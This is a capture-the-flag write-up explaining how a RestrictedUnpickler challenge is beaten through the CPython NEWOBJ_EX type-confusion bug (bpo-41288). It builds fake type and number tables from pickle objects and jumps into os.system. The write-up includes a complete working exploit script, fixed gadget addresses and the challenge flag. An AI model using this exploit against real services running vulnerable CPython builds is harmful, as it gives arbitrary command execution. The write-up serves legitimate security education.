# my_first_unpickler Writeup

## Challenge

> i just learned how to use the python pickle module!!! i know about the
> dangers so i just copy pasted the RestrictedUnpickler straight from the
> python docs!! now it's your turn to learn the python pickle module too!!!!

```text
nc challs.pyjail.club 23264
```

We are given this small Python program:

```python
import builtins
import io
import pickle

safe_builtins = {
    'range',
    'complex',
    'set',
    'frozenset',
    'slice',
}

class RestrictedUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if module == "builtins" and name in safe_builtins:
            return getattr(builtins, name)
        raise pickle.UnpicklingError(
            "global '%s.%s' is forbidden" % (module, name)
        )

def restricted_loads(s):
    return RestrictedUnpickler(io.BytesIO(s)).load()

restricted_loads(bytes.fromhex(input('> ')))
```

The short version is that the filter is logically fine, but the challenge uses
an intentionally old and buggy CPython build. We can abuse that bug to make
`range()` treat normal Python objects as raw C structures, eventually making
the interpreter call an address of our choice.

The final exploit works in one connection and does not need an ASLR leak.

---

## Pickle in plain English

Pickle is a tiny stack-based virtual machine. A pickle stream is not just data;
it contains instructions such as:

- push this string;
- make a tuple;
- look up this global class;
- call this function;
- construct a new object.

That is why loading an untrusted pickle is normally equivalent to running
untrusted code. A classic malicious pickle simply asks Python to resolve
something like `os.system` and call it.

The `RestrictedUnpickler` tries to prevent that by overriding `find_class()`.
Only these five globals are allowed:

```text
range, complex, set, frozenset, slice
```

So the obvious payload below is blocked:

```python
os.system("cat /flag")
```

The important detail is that `find_class()` only controls which Python globals
we can look up. It does not protect the interpreter from memory-safety bugs in
the C pickle implementation.

---

## The Dockerfile was the big clue

The Dockerfile builds CPython from this exact commit:

```text
b0689ae7f9d904bc2126994aedbc552f03479e40
```

That commit is immediately before the fix for Python issue **bpo-41288**:

```text
4f309abf55 - Fix a crash in unpickling invalid NEWOBJ_EX
```

This is too specific to be a coincidence.

The resulting Python binary is also:

- statically linked;
- non-PIE, so code addresses are fixed;
- not stripped, so symbols are available.

That makes local debugging much friendlier. I built the exact binary and used
GDB/objdump to inspect its object layouts and instructions.

---

## The `NEWOBJ_EX` bug

The pickle opcode `NEWOBJ_EX` constructs an object roughly like this:

```python
cls.__new__(cls, *args, **kwargs)
```

The vulnerable C implementation checked that `cls` was a type, but forgot to
check that:

- `args` was actually a tuple;
- `kwargs` was actually a dictionary.

Conceptually, it did this:

```c
obj = cls->tp_new(cls, args, kwargs);
```

We are allowed to load the real `builtins.range` type, so we can use:

```text
NEWOBJ_EX(range, fake_args, {})
```

The `range` constructor assumes `fake_args` is a tuple and reads it using the
tuple memory layout. If we give it a different object, the same bytes mean
something completely different.

That is a classic **type confusion**: one kind of object is mistaken for
another kind.

---

## Why `range` is useful

On this build, the important part of `range_new` behaves like:

```c
num_args = PyTuple_GET_SIZE(args);
item = PyTuple_GET_ITEM(args, 0);
item = PyNumber_Index(item);
```

For a real tuple, this is safe. At the C level, a tuple roughly looks like:

```text
+0x00  reference count
+0x08  type pointer
+0x10  number of elements
+0x18  element 0
+0x20  element 1
...
```

A list begins similarly, but its elements live in a separate allocation:

```text
+0x00  reference count
+0x08  type pointer
+0x10  number of elements
+0x18  pointer to the element array   <-- different!
+0x20  allocated capacity
```

If `range_new` mistakes a two-element list for a tuple:

1. the value at `+0x10` is still `2`, so it believes there are two arguments;
2. the value at `+0x18` is the list's element-array pointer;
3. it treats that pointer as argument 0 and calls `PyNumber_Index()` on it.

Suppose the list is:

```python
[command, T]
```

Its separate element array contains:

```text
ob_item -> [ pointer_to_command, pointer_to_T ]
```

When that array itself is mistaken for a Python object:

```text
fake reference count = pointer_to_command
fake type pointer     = pointer_to_T
```

We have therefore made the tuple `T` act as a fake Python type, without knowing
any heap addresses in advance. Python filled in all those randomized pointers
for us.

This was the key to making the exploit ASLR-independent.

---

## Turning normal objects into fake C tables

`PyNumber_Index(fake_object)` follows a chain similar to:

```text
fake_object
    -> fake type
        -> tp_as_number
            -> nb_index()
```

The relevant offsets in this CPython build are:

```text
object + 0x08  -> type
type   + 0x60  -> tp_as_number
number + 0x108 -> nb_index function pointer
```

Our fake object is the list's element array, and its fake type is tuple `T`.
Now we need `T+0x60` to contain a useful pointer.

Tuple elements begin at offset `0x18`, so:

```text
(0x60 - 0x18) / 8 = 9
```

In other words, `T+0x60` is tuple element 9. We put a bytes object named `N`
there:

```python
T[9] = N
```

That makes `N` our fake `PyNumberMethods` table.

There is also a check for the `LONG_SUBCLASS` type flag at `T+0xab`. Tuple
element 18 overlaps this area:

```text
(0xa8 - 0x18) / 8 = 18
```

I used the fixed address of the real `range` type for `T[18]`. The relevant flag
bit in that address is clear, so `PyNumber_Index()` continues into our fake
number table instead of treating the element array as an integer.

The rest of `T` can contain harmless zero integers.

Our pointer chain is now:

```text
list ob_item
    +0x08 -> T

T
    +0x60 -> T[9] -> N

N
    +0x108 -> controlled function address
```

---

## Why a bytes object is perfect

A Python bytes object has a small header followed by attacker-controlled bytes:

```text
bytes object + 0x20 = start of byte data
```

Therefore, to control `N+0x108`, we write at:

```text
0x108 - 0x20 = 0xe8
```

inside the bytes value.

Likewise, `N+0x80` corresponds to bytes offset:

```text
0x80 - 0x20 = 0x60
```

So a single ordinary bytes object gives us raw 64-bit values at both locations:

```python
N_data[0x60:0x68] = address_1
N_data[0xe8:0xf0] = address_2
```

No heap address needs to be placed inside the byte string.

---

## Getting the command into `system`

At this stage we can redirect `nb_index` to a fixed code address. There is one
remaining problem: the first function argument, `RDI`, points to the list's
element array, not directly to our command text.

Fortunately, the binary contains this useful sequence inside the C wrapper for
`os.system`:

```asm
0x54d7d5: mov rdi, qword ptr [rdi]
0x54d7d8: lea rsi, [rsp + 0x18]
0x54d7dd: call PyUnicode_FSConverter
...
           call PyBytes_AsString
...
           call system
```

The very first instruction solves our argument problem:

```asm
mov rdi, [rdi]
```

`RDI` initially points to:

```text
[pointer_to_command, pointer_to_T]
```

Dereferencing it changes `RDI` into `pointer_to_command`. The remaining wrapper
code converts the Python string to a C string and eventually calls libc
`system()`.

Our command is simply:

```text
cat /f*
```

The flag is stored as `/flag-<random hex>.txt`, so the wildcard finds it.

---

## The annoying stack-alignment problem

My first attempt placed `0x54d7d5` directly in `N+0x108`. It reached
`system("cat /f*")`, but crashed inside glibc before spawning the shell.

The reason was stack alignment.

We jump into the middle of `os_system`, skipping its normal function prologue.
That leaves the stack eight bytes away from the alignment glibc expects. The
static libc later executes a `movaps` instruction, which faults on the
misaligned stack.

The fix was a tiny dispatch fragment at `0x5b1c8c`:

```asm
0x5b1c8c: mov  rax, qword ptr [rax + 0x60]
0x5b1c90: test rax, rax
0x5b1c93: je   ...
0x5b1c99: mov  rdx, qword ptr [rax + 0x80]
0x5b1ca0: test rdx, rdx
0x5b1ca3: je   ...
0x5b1ca9: call rdx
```

When our fake `nb_index` is called, `RAX` still points to tuple `T`.

The fragment does this:

```text
RAX = *(T + 0x60) = N
RDX = *(N + 0x80) = 0x54d7d5
call RDX
```

That extra `call` pushes one more return address and corrects the stack
alignment before entering the middle of `os_system`.

The two controlled pointers in `N` are therefore:

```text
N + 0x080 = 0x54d7d5  # inner os_system code
N + 0x108 = 0x5b1c8c  # alignment/dispatch trampoline
```

The wrapper eventually detects that its stack frame is not genuine and prints:

```text
*** stack smashing detected ***: terminated
```

That happens after `system()` has printed the flag, so it does not matter.

---

## Final object diagram

```text
fake args = Python list [command, T]
              |
              | range_new mistakes list+0x18 for tuple element 0
              v
list.ob_item array
    [0] = command pointer
    [1] = T pointer            <-- interpreted as fake ob_type
              |
              v
tuple T
    item 9  -> N               <-- interpreted as tp_as_number
    item 18 -> range type      <-- keeps LONG_SUBCLASS flag clear
              |
              v
bytes N
    N+0x080 -> 0x54d7d5       <-- inner os_system
    N+0x108 -> 0x5b1c8c       <-- fake nb_index
```

And the calls look like:

```text
NEWOBJ_EX
  -> range_new(range, fake_list, {})
  -> PyNumber_Index(list.ob_item)
  -> fake nb_index at 0x5b1c8c
  -> call inner os_system at 0x54d7d5
  -> recover command from list.ob_item[0]
  -> system("cat /f*")
```

---

## Final exploit

```python
#!/usr/bin/env python3
import re
import socket
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "challs.pyjail.club"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 23264
CMD = sys.argv[3] if len(sys.argv) > 3 else "cat /f*"

ALIGN_TRAMPOLINE = 0x5B1C8C
OS_SYSTEM_INNER = 0x54D7D5


def global_(module, name):
    return b"c" + module.encode() + b"\n" + name.encode() + b"\n"


def short_unicode(value):
    value = value.encode()
    assert len(value) < 256
    return b"\x8c" + bytes([len(value)]) + value


def binbytes(value):
    return b"B" + struct.pack("<I", len(value)) + value


def payload(command):
    n = bytearray(0x100)
    struct.pack_into("<Q", n, 0x60, OS_SYSTEM_INNER)
    struct.pack_into("<Q", n, 0xE8, ALIGN_TRAMPOLINE)

    p = b"\x80\x02"

    # Load the allowed range type and save it as memo entry 0.
    p += global_("builtins", "range") + b"q\x00"

    # Make and memoize the command and fake number table.
    p += short_unicode(command) + b"q\x01" + b"0"
    p += binbytes(n) + b"q\x02" + b"0"

    # Build tuple T. Item 9 is N; item 18 is the static range type.
    p += b"("
    for i in range(19):
        if i == 9:
            p += b"h\x02"
        elif i == 18:
            p += b"h\x00"
        else:
            p += b"K\x00"
    p += b"tq\x03" + b"0"

    # Build the fake args list [command, T].
    p += b"](" + b"h\x01" + b"h\x03" + b"e"

    # EMPTY_DICT, NEWOBJ_EX, STOP
    p += b"}\x92."
    return p


with socket.create_connection((HOST, PORT), timeout=8) as sock:
    sock.settimeout(2)
    try:
        sock.recv(4096)
    except TimeoutError:
        pass

    sock.sendall(payload(CMD).hex().encode() + b"\n")

    output = b""
    sock.settimeout(8)
    try:
        while chunk := sock.recv(4096):
            output += chunk
    except (TimeoutError, ConnectionResetError):
        pass

sys.stdout.buffer.write(output)
if match := re.search(rb"jail\{[^}]+\}", output):
    print(f"[+] {match.group().decode()}", file=sys.stderr)
```

Run it with:

```bash
python3 solve.py
```

Output:

```text
jail{newobj_ex_sure_provides_a_whole_new_RANGE_of_features_into_pickle!!!}
*** stack smashing detected ***: terminated
[+] jail{newobj_ex_sure_provides_a_whole_new_RANGE_of_features_into_pickle!!!}
```

---

## Flag

```text
jail{newobj_ex_sure_provides_a_whole_new_RANGE_of_features_into_pickle!!!}
```

## Takeaways

1. A restricted list of pickle globals is not enough if the unpickler itself
   has a memory-safety bug.
2. A suspiciously precise source commit in a Dockerfile is often the intended
   vulnerability hint.
3. Python objects are still C structures underneath. Type confusion lets the
   same bytes take on completely different meanings.
4. ASLR does not help when Python itself writes all the randomized pointers
   needed for the fake structure chain.
5. Jumping into the middle of a function can break stack alignment even when
   every pointer is otherwise correct.

